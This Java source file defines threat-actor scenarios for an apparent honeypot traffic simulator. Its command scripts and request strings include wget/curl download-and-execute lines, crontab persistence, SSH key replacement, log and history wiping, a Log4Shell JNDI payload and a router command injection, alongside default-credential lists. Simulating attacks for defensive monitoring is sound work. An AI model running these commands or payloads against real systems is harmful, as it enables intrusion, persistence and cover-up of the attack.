package com.tkrcet.honeygraph.simulator;

import java.util.List;

/**
 * Threat actor profiles used by the simulator. Each profile mirrors behaviour commonly reported for
 * real honeynet traffic (IoT botnets, cryptominers, SSH persistence crews, web exploit scanners).
 * All addresses generated from these profiles are synthetic.
 */
final class ThreatScenarios {

    private ThreatScenarios() {
    }

    record Origin(String countryCode, String country, double lat, double lon, String asn, String asnOrg, String prefix) {
    }

    record Payload(String filename, String path) {
    }

    record Scenario(
            String name,
            int weight,
            int poolSize,
            List<Origin> origins,
            List<String> targets,
            List<Integer> ports,
            List<String> credentials,
            int minLogins,
            int maxLogins,
            double successRate,
            List<String> distributionHosts,
            List<Payload> payloads,
            double payloadRate,
            List<List<String>> commandScripts,
            List<String> httpRequests,
            List<String> exploits,
            String clientVersion) {
    }

    static final List<String> COMMON_CREDS = List.of(
            "root:root", "root:123456", "admin:admin", "root:password", "root:admin", "ubuntu:ubuntu",
            "user:user", "test:test", "oracle:oracle", "pi:raspberry", "root:12345", "admin:1234",
            "root:toor", "guest:guest", "postgres:postgres", "git:git", "ftpuser:ftpuser", "root:qwerty");

    static final List<Scenario> ALL = List.of(
            new Scenario("Mirai-variant IoT botnet", 26, 40,
                    List.of(new Origin("CN", "China", 31.23, 121.47, "AS4134", "Chinanet", "61.177"),
                            new Origin("BR", "Brazil", -23.55, -46.63, "AS28573", "Claro NXT", "177.92"),
                            new Origin("VN", "Vietnam", 21.03, 105.85, "AS45899", "VNPT Corp", "113.160"),
                            new Origin("IN", "India", 28.61, 77.21, "AS9829", "BSNL", "117.200"),
                            new Origin("EG", "Egypt", 30.04, 31.24, "AS8452", "TE Data", "156.204")),
                    List.of("hp-mum-iot", "hp-hyd-ssh", "hp-mum-iot"), List.of(23, 2323, 22),
                    List.of("root:xc3511", "root:vizxv", "admin:admin", "root:888888", "support:support",
                            "root:default", "root:hi3518", "root:7ujMko0admin", "user:user", "root:anko"),
                    3, 14, 0.45,
                    List.of("45.95.147.12", "185.225.74.51"),
                    List.of(new Payload("mirai.arm7", "/bins/"), new Payload("mirai.mips", "/bins/"),
                            new Payload("mirai.x86", "/bins/"), new Payload("sora.arm", "/")),
                    0.75,
                    List.of(List.of("enable", "system", "shell", "sh", "/bin/busybox MIRAI"),
                            List.of("cd /tmp || cd /var/run || cd /mnt", "wget http://{host}{path}{file}",
                                    "chmod 777 {file}", "./{file} telnet.scan", "rm -rf {file}")),
                    List.of(), List.of(), "SSH-2.0-Go"),

            new Scenario("Kinsing cryptomining group", 16, 18,
                    List.of(new Origin("RU", "Russia", 55.75, 37.62, "AS49505", "Selectel", "92.53"),
                            new Origin("NL", "Netherlands", 52.37, 4.90, "AS14061", "DigitalOcean", "164.90"),
                            new Origin("DE", "Germany", 50.11, 8.68, "AS24940", "Hetzner Online", "65.21"),
                            new Origin("US", "United States", 40.71, -74.00, "AS16276", "OVH US", "51.79")),
                    List.of("hp-sgp-db", "hp-hyd-ssh", "hp-sgp-db"), List.of(6379, 22, 3306),
                    List.of("root:redis", "root:123456", "ubuntu:ubuntu", "root:P@ssw0rd", "admin:admin123", "redis:redis"),
                    1, 8, 0.6,
                    List.of("194.38.20.199", "195.3.146.118"),
                    List.of(new Payload("kinsing", "/"), new Payload("kdevtmpfsi", "/"), new Payload("xmrig", "/xm/")),
                    0.85,
                    List.of(List.of("uname -a", "nproc", "cat /proc/cpuinfo | grep name | head -n 1", "free -m"),
                            List.of("pkill -f xmrig", "curl -fsSL http://{host}{path}{file} -o /tmp/{file}",
                                    "chmod +x /tmp/{file}",
                                    "(crontab -l ; echo \"* * * * * /tmp/{file}\") | crontab -",
                                    "/tmp/{file} -o stratum+tcp://pool.minexmr.example:4444 -u 4A9Fmonero")),
                    List.of(), List.of(), "SSH-2.0-libssh2_1.9.0"),

            new Scenario("Outlaw/Dota3 SSH persistence crew", 12, 14,
                    List.of(new Origin("RO", "Romania", 44.43, 26.10, "AS9050", "Telekom Romania", "86.120"),
                            new Origin("DE", "Germany", 52.52, 13.40, "AS51167", "Contabo", "62.171"),
                            new Origin("US", "United States", 37.77, -122.42, "AS14061", "DigitalOcean", "159.223")),
                    List.of("hp-hyd-ssh", "hp-hyd-ssh", "hp-sgp-db"), List.of(22, 2222),
                    List.of("root:root", "root:1qaz2wsx", "admin:passw0rd", "ubuntu:123456", "oracle:oracle123", "root:Huawei@123"),
                    2, 10, 0.55,
                    List.of("45.9.148.99", "193.142.146.35"),
                    List.of(new Payload("dota3.tar.gz", "/"), new Payload(".rsync.tgz", "/")),
                    0.7,
                    List.of(List.of("cat /proc/cpuinfo | grep name | wc -l", "whoami", "uname -m", "lscpu | grep Model", "w"),
                            List.of("cd ~; chattr -ia .ssh; lockr -ia .ssh",
                                    "cd ~ && rm -rf .ssh && mkdir .ssh && echo \"ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1 outlaw-bot\">>.ssh/authorized_keys && chmod -R go= ~/.ssh",
                                    "wget http://{host}{path}{file}", "tar xzf {file}", "history -c; rm -rf /var/log/wtmp ~/.bash_history")),
                    List.of(), List.of(), "SSH-2.0-PUTTY"),

            new Scenario("Gafgyt DDoS herd", 10, 22,
                    List.of(new Origin("US", "United States", 33.75, -84.39, "AS7922", "Comcast", "73.162"),
                            new Origin("PK", "Pakistan", 24.86, 67.01, "AS17557", "PTCL", "39.42"),
                            new Origin("IN", "India", 19.08, 72.88, "AS55836", "Reliance Jio", "49.36")),
                    List.of("hp-mum-iot", "hp-hyd-ssh"), List.of(23, 22),
                    List.of("root:12345", "admin:password", "root:Zte521", "default:default", "root:1234", "telnet:telnet"),
                    4, 20, 0.35,
                    List.of("103.145.13.77"),
                    List.of(new Payload("gafgyt.x86", "/"), new Payload("bashlite.sh", "/")),
                    0.65,
                    List.of(List.of("cd /tmp; wget http://{host}{path}{file}; chmod +x {file}; ./{file}",
                            "killall -9 telnetd", "./{file} udpflood 203.0.113.50 80 60")),
                    List.of(), List.of(), "SSH-2.0-OpenSSH_7.4p1"),

            new Scenario("Web exploitation scanners", 14, 30,
                    List.of(new Origin("US", "United States", 39.04, -77.49, "AS16509", "Amazon AWS", "3.88"),
                            new Origin("CN", "China", 39.90, 116.40, "AS37963", "Alibaba Cloud", "47.92"),
                            new Origin("SG", "Singapore", 1.35, 103.82, "AS135377", "UCloud", "152.32"),
                            new Origin("FR", "France", 48.86, 2.35, "AS12876", "Scaleway", "51.15")),
                    List.of("hp-fra-web", "hp-sao-ics", "hp-fra-web"), List.of(80, 8080, 443),
                    List.of(), 0, 0, 0.0,
                    List.of("141.98.10.63", "45.142.122.11"),
                    List.of(new Payload("sh", "/"), new Payload("loader.sh", "/")),
                    0.4,
                    List.of(),
                    List.of("/cgi-bin/luci/;stok=/locale?form=country&operation=write&country=$(wget http://{host}/sh)",
                            "/boaform/admin/formLogin?username=admin&psd=admin", "/GponForm/diag_Form?images/",
                            "/.env", "/wp-login.php", "/actuator/gateway/routes", "/?x=${jndi:ldap://{host}:1389/a}",
                            "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "/HNAP1/", "/setup.cgi?next_file=netgear.cfg&todo=syscmd"),
                    List.of("CVE-2021-44228 (Log4Shell)", "CVE-2023-1389 (TP-Link Archer RCE)", "CVE-2018-10561 (GPON)",
                            "CVE-2017-9841 (PHPUnit RCE)", "CVE-2022-22947 (Spring Cloud Gateway)"),
                    "Mozilla/5.0 zgrab/0.x"),

            new Scenario("SMB worm (EternalBlue)", 7, 12,
                    List.of(new Origin("TW", "Taiwan", 25.03, 121.57, "AS3462", "HiNet", "114.35"),
                            new Origin("KR", "South Korea", 37.57, 126.98, "AS4766", "Korea Telecom", "121.140"),
                            new Origin("RU", "Russia", 59.93, 30.36, "AS12389", "Rostelecom", "95.55")),
                    List.of("hp-vir-smb"), List.of(445, 1433),
                    List.of("sa:", "sa:sa", "sa:123456"), 0, 6, 0.3,
                    List.of("91.241.19.84"),
                    List.of(new Payload("mssecsvc.exe", "/"), new Payload("lsass.dll", "/"), new Payload("mozi.m", "/")),
                    0.5,
                    List.of(), List.of(),
                    List.of("MS17-010 (EternalBlue)", "CVE-2020-0796 (SMBGhost)"), "SMB 1.0"),

            new Scenario("Internet-wide scanners", 15, 60,
                    List.of(new Origin("US", "United States", 37.39, -122.08, "AS398324", "Censys", "167.94"),
                            new Origin("NL", "Netherlands", 52.37, 4.90, "AS202425", "IP Volume", "89.248"),
                            new Origin("GB", "United Kingdom", 51.51, -0.13, "AS211298", "Driftnet", "185.180"),
                            new Origin("BG", "Bulgaria", 42.70, 23.32, "AS204428", "SS-Net", "45.135"),
                            new Origin("IR", "Iran", 35.69, 51.39, "AS58224", "TCI", "5.120"),
                            new Origin("ID", "Indonesia", -6.21, 106.85, "AS7713", "Telkom Indonesia", "36.88")),
                    List.of("hp-hyd-ssh", "hp-mum-iot", "hp-fra-web", "hp-vir-smb", "hp-sgp-db", "hp-sao-ics"),
                    List.of(22, 23, 80, 443, 445, 502, 3389, 5900, 6379, 9200, 2375, 27017),
                    COMMON_CREDS, 0, 3, 0.05,
                    List.of(), List.of(), 0,
                    List.of(), List.of(), List.of(), "SSH-2.0-OpenSSH_8.9"));
}
